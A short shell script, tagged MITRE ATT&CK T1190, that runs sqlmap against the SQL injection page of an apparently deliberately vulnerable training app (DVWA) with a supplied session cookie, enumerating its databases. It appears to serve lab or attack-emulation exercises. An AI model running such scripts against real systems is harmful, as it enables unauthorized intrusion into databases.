#!/bin/sh
# MITRE ATT&CK: T1190 - Exploit Public-Facing Application
TARGET="${TARGET:-proxy}"
COOKIE="${COOKIE:?Fournir un cookie de session valide (ex: COOKIE='security=low; PHPSESSID=...')}"

echo "[*] Injection SQL sur http://$TARGET/vulnerabilities/sqli/"
sqlmap -u "http://$TARGET/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="$COOKIE" \
  --batch --dbs --level=1 --risk=1